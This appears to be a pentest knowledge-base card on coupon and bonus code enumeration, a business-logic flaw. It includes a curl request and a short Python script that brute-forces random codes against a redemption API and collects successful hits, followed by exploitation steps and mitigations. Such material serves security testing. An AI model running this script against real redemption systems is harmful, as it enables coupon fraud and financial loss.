---
title: Coupon / Bonus Code Enumeration (Bulk Redemption and Cash-Out)
cve: None (business logic)
severity: high
cvss: 8.3
product: In-house campaign / redemption code system
versions: Any
ports: 80, 443
keywords: coupon code, bonus, redemption, enumeration, coupon, claim
entry: /api/coupon/redeem  /api/promo/exchange
verified: false
sources: Compiled from public material (business logic, no CVE)
---

## Fingerprint

```
POST /api/coupon/redeem {"code":"ABCD1234"}
GET  /api/promo/list
```

## Prerequisites

- Regular member; codes are short or sequential (6-8 alphanumeric characters).

## PoC

```bash
# 1) First try your own code to confirm response differences (success/used/nonexistent)
curl -s -X POST https://target/api/coupon/redeem -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d '{"code":"AAAA0001"}'

# 2) Small dictionary enumeration (rate-limited, 200 attempts first to prove feasibility)
python3 - <<'PY'
import requests, random, string
t="https://target"; tk="<token>"
ok=[]
for _ in range(200):
    code=''.join(random.choices(string.ascii_uppercase+string.digits, k=8))
    r=requests.post(f"{t}/api/coupon/redeem", json={"code":code},
                    headers={"Authorization":f"Bearer {tk}"}, timeout=5)
    if r.status_code==200 and '"code":0' in r.text: ok.append((code, r.text[:80]))
print(len(ok), ok[:3])
PY
# Verdict: a successful redemption = hit (concurrency makes it faster)
```

## Exploitation Steps

1. First examine the code rules (length/character set/whether sequential);
2. Use a 200-attempt small sample to prove enumerability; do not brute-force at scale;
3. After a hit, calculate the monetary value and clearly state the "bulk cash-out" impact;
4. Evidence: successful codes + redemption responses + balance changes.

## Remediation and Mitigation

- Code length ≥12 random + one-time use + bound to campaign and user; failed redemption counters and rate limiting;
- Add behavioral risk control to the redemption endpoint (reject high frequency from the same IP/device).

## References

- OWASP WSTG-BUSL-04; CWE-799.
